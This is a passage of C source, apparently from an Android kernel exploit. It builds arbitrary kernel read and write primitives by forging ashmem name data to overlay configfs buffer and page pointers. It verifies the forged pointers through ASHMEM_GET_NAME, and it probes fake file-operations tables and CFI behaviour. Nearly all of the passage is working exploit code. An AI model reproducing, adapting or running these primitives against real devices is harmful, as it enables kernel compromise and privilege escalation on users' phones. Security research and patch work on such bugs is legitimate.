  }

  munmap(sqes, p.sq_entries * sizeof(struct uring_sqe));
  munmap(cq_ptr, cq_sz);
  munmap(sq_ptr, sq_sz);
  close(ring_fd);

  if (result < 0) {
    errno = (int)(-result);
    return -1;
  }
  return result;
}

static ssize_t uring_pwrite(int fd, const void *buf, size_t count, off_t offset) {
  return uring_rw(fd, IORING_OP_WRITEV, (void *)buf, count, offset);
}

static ssize_t uring_pread(int fd, void *buf, size_t count, off_t offset) {
  return uring_rw(fd, IORING_OP_READV, buf, count, offset);
}

ssize_t configfs_write_once(int fd, uintptr_t target, const void *data, size_t len) {
  unsigned char blob[128];
  memset(blob, 0, sizeof(blob));
  put64(blob, CFG_BIN_BUFFER_OFF - ASHMEM_NAME_PREFIX_LEN, target);
  put32(blob, CFG_BIN_BUFFER_SIZE_OFF - ASHMEM_NAME_PREFIX_LEN, len);
  put32(blob, CFG_CB_MAX_SIZE_OFF - ASHMEM_NAME_PREFIX_LEN, 0);
#if defined(RMG_DIAG_CFI_ONLY) && RMG_DIAG_CFI_ONLY && \
    defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  int trace_cfi_write = target == binwrite_target &&
      len == sizeof("CFI_FRIENDLY_CONFIGFS_BIN_WRITE_OK");
  if (trace_cfi_write)
    rmg_diag_checkpoint("cfi-configfs-write-start", target, len);
#else
  int trace_cfi_write = 0;
#endif
  errno = 0;
  int set_ret = try_set_ashmem_name_blob_internal(
      fd, blob, sizeof(blob), trace_cfi_write);
  int set_errno = errno;
  if (set_ret != 0) {
#if defined(RMG_DIAG_CFI_ONLY) && RMG_DIAG_CFI_ONLY && \
    defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    if (trace_cfi_write)
      rmg_diag_checkpoint("cfi-configfs-name-fail", set_errno, 0);
#endif
    errno = set_errno;
    return -1;
  }

#if defined(RMG_DIAG_CFI_ONLY) && RMG_DIAG_CFI_ONLY && \
    defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  if (trace_cfi_write)
    rmg_diag_checkpoint("cfi-configfs-pwrite-enter", target, len);
#endif
  errno = 0;
  ssize_t wr = pwrite(fd, data, len, 0);
  int write_errno = errno;
#if defined(RMG_DIAG_CFI_ONLY) && RMG_DIAG_CFI_ONLY && \
    defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  if (trace_cfi_write)
    rmg_diag_checkpoint("cfi-configfs-pwrite-return",
                        (unsigned long long)(long long)wr, write_errno);
#endif
  errno = write_errno;
  return wr;
}

ssize_t configfs_read_once(int fd, uintptr_t target, void *data, size_t len) {
  (void)fd;
  int read_fd = open(ashmem_path, O_RDWR | O_CLOEXEC);
  if (read_fd < 0)
    return -1;

  unsigned char blob[128];
  memset(blob, 0, sizeof(blob));
  /* Keep the user-controlled part of ashmem's name non-empty through the
   * five bytes preceding buffer->page. This lets ASHMEM_GET_NAME return the
   * forged pointer for verification instead of substituting "dev/ashmem"
   * at the first NUL. These bytes are only padding in the configfs view. */
  memset(blob, 1, CFG_PAGE_OFF - ASHMEM_NAME_PREFIX_LEN);
  /* configfs_read_file with needs_read_fill=0 never touches configfs inode
   * metadata; it directly calls simple_read_from_buffer(page, count).
   * Use a fresh ashmem file and plain read(): file->f_pos is then guaranteed
   * to start at zero. This vendor's pread64 path delivered a corrupted
   * loff_t to the forged callback even when userspace passed offset zero. */
  put64(blob, CFG_PAGE_OFF - ASHMEM_NAME_PREFIX_LEN, target);
  put32(blob, CFG_NEEDS_READ_FILL_OFF - ASHMEM_NAME_PREFIX_LEN, 0);
  errno = 0;
  int set_ret = try_set_ashmem_name_blob(read_fd, blob, sizeof(blob));
  int set_errno = errno;
  if (set_ret != 0) {
    close(read_fd);
    errno = set_errno;
    return -1;
  }

  /* ASHMEM_GET_NAME is only a useful verification oracle when the pointer
   * has no embedded NUL: get_name() copies a C string and cannot return the
   * bytes after a zero (page-aligned kernel addresses normally start with
   * two). try_set_ashmem_name_blob still reconstructs those zeros in the
   * kernel object via descending-prefix writes. */
  int target_has_zero = 0;
  for (size_t i = 0; i < sizeof(target); i++) {
    if (((target >> (i * 8)) & 0xff) == 0) {
      target_has_zero = 1;
      break;
    }
  }
  if (!target_has_zero) {
    char name_check[ASHMEM_NAME_LEN];
    memset(name_check, 0, sizeof(name_check));
    if (ioctl(read_fd, ASHMEM_GET_NAME, name_check) != 0) {
      int saved = errno;
      close(read_fd);
      errno = saved;
      return -1;
    }
    uintptr_t page_check = 0;
    memcpy(&page_check, name_check +
           (CFG_PAGE_OFF - ASHMEM_NAME_PREFIX_LEN), sizeof(page_check));
    if (page_check != target) {
      pr_warning("configfs read state mismatch target=%016zx page=%016zx\n",
                 target, page_check);
      close(read_fd);
      errno = EFAULT;
      return -1;
    }
  }

#if RMG_DIAG_FOPS_READBACK_SIZE_PROBE || RMG_DIAG_CFI_FOPS_SIZE_PROBE
  /* The unmodified ashmem read_iter returns EOF when size is zero. For this
   * single fops-table probe, set only this temporary ashmem area's size to
   * len. If the original ashmem read_iter is still active, it should now
   * return EBADF because no backing file exists; the intended configfs read
   * callback ignores ashmem size and should still return the requested bytes.
   * Closing read_fd below discards the temporary area. */
  if (target == canon_addr(ASHMEM_MISC_FOPS) && len == sizeof(uint64_t)) {
    errno = 0;
    int size_ret = ioctl(read_fd, ASHMEM_SET_SIZE, (unsigned long)len);
    int size_errno = errno;
    rmg_diag_checkpoint("fops-readback-size-probe", size_ret, size_errno);
    if (size_ret != 0) {
      close(read_fd);
      errno = size_errno ? size_errno : EIO;
      return -1;
    }
  }
#endif

  errno = 0;
  ssize_t ret = read(read_fd, data, len);
  int saved = errno;
#if RMG_DIAG_CFI_FOPS_READBACK_STOP || \
    RMG_DIAG_CFI_FOPS_PREWRITE_READBACK
  if (target == fake_fops + FOPS_FLUSH_OFF &&
      len == sizeof(uint64_t)) {
    uint64_t observed_flush = 0;
    memcpy(&observed_flush, data, sizeof(observed_flush));
    rmg_diag_checkpoint("fops-flush-preclose",
                        (unsigned long long)(long long)ret,
                        observed_flush);
  }
#endif
  close(read_fd);
  errno = saved;
  return ret;
}

int is_direct_ptr(uintptr_t value) {
  return value >= DIRECT_MAP_BASE && value < DIRECT_MAP_END;
}

uint64_t kernel_read64(int fd, uintptr_t target) {
  uint64_t value = 0;
  ssize_t n = kernel_read_data(fd, target, &value, sizeof(value));
  if (n != (ssize_t)sizeof(value)) {
    return 0;
  }
  return value;
}

ssize_t kernel_write_data(int fd, uintptr_t target, const void *data, size_t len) {
  return configfs_write_once(fd, target, data, len);
}

ssize_t kernel_read_data(int fd, uintptr_t target, void *data, size_t len) {
  return configfs_read_once(fd, target, data, len);
}
